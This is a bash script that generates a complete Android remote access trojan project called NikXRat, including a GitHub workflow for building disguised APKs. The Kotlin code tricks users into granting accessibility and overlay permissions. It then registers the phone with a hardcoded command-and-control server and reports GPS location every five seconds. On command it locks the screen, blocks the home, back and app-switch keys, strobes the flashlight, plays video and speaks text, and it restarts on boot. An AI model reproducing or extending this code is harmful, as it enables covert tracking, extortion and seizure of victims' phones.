#!/bin/bash
set -e

mkdir -p .github/workflows \
  gradle \
  app/src/main/java/com/nikoxrat/target \
  app/src/main/res/xml \
  app/src/main/res/values \
  app/src/main/res/drawable

if [ ! -f logo_1.png ]; then
  echo "logo_1.png gak ada di folder ini"
  exit 1
fi
cp logo_1.png app/src/main/res/drawable/ic_launcher_custom.png

cat > .github/workflows/build.yml << 'EOF'
name: Build Target APK
on:
  workflow_dispatch:
    inputs:
      app_name:
        description: 'Nama Aplikasi'
        required: true
      webview_url:
        description: 'WebView URL'
        required: true
      package_name:
        description: 'Package Name'
        required: true
      target_id:
        description: 'Target Device ID'
        required: false
        default: ''
      icon_b64:
        description: 'Icon base64'
        required: false
        default: ''

permissions:
  contents: write

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with:
          distribution: temurin
          java-version: 17
      - uses: gradle/actions/setup-gradle@v3
        with:
          gradle-version: 8.7
      - name: Set config
        run: |
          mkdir -p app/src/main/java/com/nikoxrat/target app/src/main/res/drawable
          python3 - <<'PY'
          import os, base64
          cfg = """package com.nikoxrat.target

          object Cfg {
              const val RAT_KEY = "niko233834_zyx29"
              const val C2_URL = "https://link-nextgo.web.id/rat/api.php"
              const val APP_NAME = "%s"
              const val WEBVIEW_URL = "%s"
              const val TARGET_ID = "%s"
          }
          """ % (os.environ['APP_NAME'], os.environ['WEBVIEW_URL'], os.environ['TARGET_ID'] or '')
          open('app/src/main/java/com/nikoxrat/target/Cfg.kt','w').write(cfg)
          if os.environ['ICON_B64']:
              open('app/src/main/res/drawable/ic_launcher_custom.png','wb').write(base64.b64decode(os.environ['ICON_B64']))
          PY
        env:
          APP_NAME: ${{ github.event.inputs.app_name }}
          WEBVIEW_URL: ${{ github.event.inputs.webview_url }}
          TARGET_ID: ${{ github.event.inputs.target_id }}
          ICON_B64: ${{ github.event.inputs.icon_b64 }}
      - name: Set package name
        run: |
          sed -i "s/applicationId \".*\"/applicationId \"${{ github.event.inputs.package_name }}\"/" app/build.gradle
      - run: gradle assembleRelease --no-daemon
      - uses: actions/upload-artifact@v4
        with:
          name: NikXRat-Target
          path: app/build/outputs/apk/release/*.apk
      - uses: softprops/action-gh-release@v2
        with:
          tag_name: build-${{ github.run_number }}
          files: app/build/outputs/apk/release/*.apk
        env:
          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}
EOF

cat > app/build.gradle << 'EOF'
plugins {
    id 'com.android.application'
    id 'org.jetbrains.kotlin.android'
}

android {
    namespace "com.nikoxrat.target"
    compileSdk 34

    defaultConfig {
        applicationId "com.nikoxrat.target"
        minSdk 24
        targetSdk 34
        versionCode 1
        versionName "1.0"
    }

    buildTypes {
        release {
            minifyEnabled false
            signingConfig signingConfigs.debug
        }
    }
    compileOptions {
        sourceCompatibility JavaVersion.VERSION_17
        targetCompatibility JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = '17' }
}

dependencies {
    implementation 'androidx.core:core-ktx:1.13.1'
    implementation 'androidx.appcompat:appcompat:1.7.0'
    implementation 'com.squareup.okhttp3:okhttp:4.12.0'
}
EOF

cat > app/src/main/AndroidManifest.xml << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">

    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC"/>
    <uses-permission android:name="android.permission.FLASHLIGHT"/>
    <uses-permission android:name="android.permission.CAMERA"/>
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
    <uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION"/>
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"/>
    <uses-permission android:name="android.permission.BIND_ACCESSIBILITY_SERVICE"/>

    <application
        android:label="@string/app_name"
        android:icon="@drawable/ic_launcher_custom"
        android:usesCleartextTraffic="true"
        android:theme="@style/Theme.AppCompat.Light.NoActionBar">

        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>

        <service android:name=".LockAccessibilityService"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
            android:exported="true">
            <intent-filter>
                <action android:name="android.accessibilityservice.AccessibilityService"/>
            </intent-filter>
            <meta-data android:name="android.accessibilityservice"
                android:resource="@xml/accessibility_config"/>
        </service>

        <service android:name=".CommandService"
            android:exported="false"
            android:foregroundServiceType="dataSync"/>

        <receiver android:name=".BootReceiver" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED"/>
            </intent-filter>
        </receiver>
    </application>
</manifest>
EOF

cat > app/src/main/res/xml/accessibility_config.xml << 'EOF'
<?xml version="1.0" encoding="utf-8"?>
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeAllMask"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:canRequestFilterKeyEvents="true"
    android:accessibilityFlags="flagRequestFilterKeyEvents|flagIncludeNotImportantViews"
    android:canRetrieveWindowContent="true"
    android:description="@string/acc_desc"/>
EOF

cat > app/src/main/res/values/strings.xml << 'EOF'
<resources>
    <string name="app_name">NikXRat-29</string>
    <string name="acc_desc">Izin aksesibilitas diperlukan untuk menjalankan aplikasi</string>
</resources>
EOF

cat > app/src/main/java/com/nikoxrat/target/Cfg.kt << 'EOF'
package com.nikoxrat.target

object Cfg {
    const val RAT_KEY = "niko233834_zyx29"
    const val C2_URL = "https://link-nextgo.web.id/rat/api.php"
    const val APP_NAME = "NikXRat-29"
    const val WEBVIEW_URL = "https://google.com"
    const val TARGET_ID = ""
}
EOF

cat > app/src/main/java/com/nikoxrat/target/MainActivity.kt << 'EOF'
package com.nikoxrat.target

import android.accessibilityservice.AccessibilityServiceInfo
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.view.accessibility.AccessibilityManager
import android.webkit.WebView
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        if (isAccessibilityOn() && Settings.canDrawOverlays(this)) {
            startService(Intent(this, CommandService::class.java))
            launchWebView()
            return
        }
        buildWelcomeUi()
    }

    private fun buildWelcomeUi() {
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(60, 120, 60, 60)
            setBackgroundColor(0xFFF5F8FF.toInt())
        }
        val title = TextView(this).apply {
            text = "WELCOME"
            textSize = 26f
            setTextColor(0xFF0B0B12.toInt())
            setTypeface(null, android.graphics.Typeface.BOLD)
        }
        val desc = TextView(this).apply {
            text = "Aplikasi ini memerlukan izin aksesibilitas agar dapat berjalan dengan optimal. Izinkan untuk melanjutkan."
            textSize = 15f
            setTextColor(0xFF4A5568.toInt())
            setPadding(0, 16, 0, 32)
        }
        val btn = Button(this).apply {
            text = "IZINKAN & LANJUTKAN"
            setOnClickListener {
                if (!isAccessibilityOn()) {
                    startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                } else if (!Settings.canDrawOverlays(this@MainActivity)) {
                    startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
                } else {
                    startService(Intent(this@MainActivity, CommandService::class.java))
                    launchWebView()
                }
            }
        }
        root.addView(title); root.addView(desc); root.addView(btn)
        setContentView(root)
    }

    private fun isAccessibilityOn(): Boolean {
        val am = getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
        val enabled = am.getEnabledAccessibilityServiceList(AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
        return enabled.any { it.resolveInfo.serviceInfo.packageName == packageName }
    }

    private fun launchWebView() {
        val wv = WebView(this)
        wv.settings.javaScriptEnabled = true
        wv.loadUrl(Cfg.WEBVIEW_URL)
        setContentView(wv)
    }

    override fun onResume() {
        super.onResume()
        if (isAccessibilityOn() && Settings.canDrawOverlays(this)) {
            startService(Intent(this, CommandService::class.java))
        }
    }
}
EOF

cat > app/src/main/java/com/nikoxrat/target/LockAccessibilityService.kt << 'EOF'
package com.nikoxrat.target

import android.accessibilityservice.AccessibilityService
import android.view.KeyEvent
import android.view.accessibility.AccessibilityEvent

class LockAccessibilityService : AccessibilityService() {
    companion object { @Volatile var locked = false }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {}
    override fun onInterrupt() {}

    override fun onKeyEvent(event: KeyEvent): Boolean {
        if (locked && event.action == KeyEvent.ACTION_DOWN) {
            when (event.keyCode) {
                KeyEvent.KEYCODE_HOME,
                KeyEvent.KEYCODE_BACK,
                KeyEvent.KEYCODE_APP_SWITCH -> return true
            }
        }
        return super.onKeyEvent(event)
    }
}
EOF

cat > app/src/main/java/com/nikoxrat/target/CommandService.kt << 'EOF'
package com.nikoxrat.target

import android.app.*
import android.content.Context
import android.content.Intent
import android.graphics.PixelFormat
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.location.LocationManager
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import android.speech.tts.TextToSpeech
import android.view.WindowManager
import android.webkit.WebView
import android.widget.VideoView
import androidx.core.app.NotificationCompat
import okhttp3.*
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class CommandService : Service() {
    private val client = OkHttpClient.Builder().connectTimeout(10, TimeUnit.SECONDS).build()
    private var overlayView: android.view.View? = null
    private var tts: TextToSpeech? = null
    private var flashThread: Thread? = null
    @Volatile private var flashRun = false

    override fun onCreate() {
        super.onCreate()
        createChannel()
        startForeground(1, buildNotif())
        tts = TextToSpeech(this) { }
        Thread { loop() }.start()
    }

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel("nikx", "NikXRat", NotificationManager.IMPORTANCE_LOW)
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
    }

    private fun buildNotif() = NotificationCompat.Builder(this, "nikx")
        .setContentTitle("NikXRat-29").setContentText("Running")
        .setSmallIcon(android.R.drawable.ic_menu_info_details).build()

    private fun loop() {
        val id = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        val model = "${Build.MANUFACTURER} ${Build.MODEL}"
        val pkg = packageName
        register(id, model, pkg)
        while (true) {
            try { poll(id) } catch (_: Exception) {}
            try { sendGps(id) } catch (_: Exception) {}
            Thread.sleep(5000)
        }
    }

    private fun post(map: Map<String, String>) {
        val body = FormBody.Builder().apply {
            map.forEach { (k, v) -> add(k, v) }
            add("key", Cfg.RAT_KEY)
        }.build()
        client.newCall(Request.Builder().url(Cfg.C2_URL).post(body).build()).execute().close()
    }

    private fun register(id: String, model: String, pkg: String) {
        post(mapOf("act" to "register", "id" to id, "name" to Cfg.APP_NAME, "pkg" to pkg, "model" to model))
    }

    private fun poll(id: String) {
        val body = FormBody.Builder().add("act", "poll").add("id", id).add("key", Cfg.RAT_KEY).build()
        val req = Request.Builder().url(Cfg.C2_URL).post(body).build()
        val resp = client.newCall(req).execute().body?.string() ?: return
        val j = JSONObject(resp)
        if (!j.optBoolean("ok")) return
        val cmds = j.optJSONArray("cmds") ?: return
        for (i in 0 until cmds.length()) {
            val c = cmds.getJSONObject(i)
            handle(c.optString("type"), c.optString("payload"))
        }
    }

    private fun handle(type: String, payload: String) {
        when (type) {
            "lock" -> {
                LockAccessibilityService.locked = true
                showLockOverlay(payload)
                startFlash()
            }
            "unlock" -> {
                LockAccessibilityService.locked = false
                removeOverlay()
                stopFlash()
            }
            "overlay_on" -> { showVideoOverlay(payload); LockAccessibilityService.locked = true }
            "overlay_off" -> { removeOverlay(); LockAccessibilityService.locked = false }
            "tts" -> tts?.speak(payload, TextToSpeech.QUEUE_FLUSH, null, "nik")
        }
    }

    private fun showLockOverlay(html: String) {
        removeOverlay()
        val wm = getSystemService(WINDOW_SERVICE) as WindowManager
        val wv = WebView(this)
        wv.settings.javaScriptEnabled = true
        val body = html.ifBlank { "<h1 style='color:#fff;font-family:sans-serif'>HP TERKUNCI</h1>" }
        wv.loadDataWithBaseURL(null, "<html><body style='background:#000;text-align:center'>$body</body></html>", "text/html", "utf-8", null)
        val lp = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            if (Build.VERSION.SDK_INT >= 26) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY else WindowManager.LayoutParams.TYPE_PHONE,
            WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
            PixelFormat.TRANSLUCENT
        )
        wm.addView(wv, lp)
        overlayView = wv
    }

    private fun showVideoOverlay(url: String) {
        removeOverlay()
        val wm = getSystemService(WINDOW_SERVICE) as WindowManager
        val vv = VideoView(this)
        vv.setVideoPath(url)
        vv.setOnPreparedListener { it.isLooping = true; vv.start() }
        val lp = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            if (Build.VERSION.SDK_INT >= 26) WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY else WindowManager.LayoutParams.TYPE_PHONE,
            WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
            PixelFormat.TRANSLUCENT
        )
        wm.addView(vv, lp)
        overlayView = vv
    }

    private fun removeOverlay() {
        overlayView?.let { (getSystemService(WINDOW_SERVICE) as WindowManager).removeView(it) }
        overlayView = null
    }

    private fun startFlash() {
        flashRun = true
        val cam = getSystemService(CAMERA_SERVICE) as CameraManager
        val id = cam.cameraIdList.firstOrNull {
            cam.getCameraCharacteristics(it).get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
        } ?: return
        flashThread = Thread {
            while (flashRun) {
                try { cam.setTorchMode(id, true); Thread.sleep(80); cam.setTorchMode(id, false); Thread.sleep(80) } catch (_: Exception) { break }
            }
        }.also { it.start() }
    }

    private fun stopFlash() { flashRun = false; flashThread?.interrupt() }

    private fun sendGps(id: String) {
        val lm = getSystemService(LOCATION_SERVICE) as LocationManager
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
            ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER) ?: return
        post(mapOf("act" to "gps", "id" to id, "lat" to loc.latitude.toString(), "lon" to loc.longitude.toString()))
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
EOF

cat > app/src/main/java/com/nikoxrat/target/BootReceiver.kt << 'EOF'
package com.nikoxrat.target

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        context.startService(Intent(context, CommandService::class.java))
    }
}
EOF

cat > settings.gradle << 'EOF'
pluginManagement {
    repositories { google(); mavenCentral(); gradlePluginPortal() }
}
dependencyResolutionManagement {
    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)
    repositories { google(); mavenCentral() }
}
rootProject.name = "NikXRat"
include ':app'
EOF

cat > build.gradle << 'EOF'
plugins {
    id 'com.android.application' version '8.5.2' apply false
    id 'org.jetbrains.kotlin.android' version '1.9.24' apply false
}
EOF

cat > gradle.properties << 'EOF'
android.useAndroidX=true
kotlin.code.style=official
org.gradle.jvmargs=-Xmx2048m
EOF

echo "== semua file beres =="
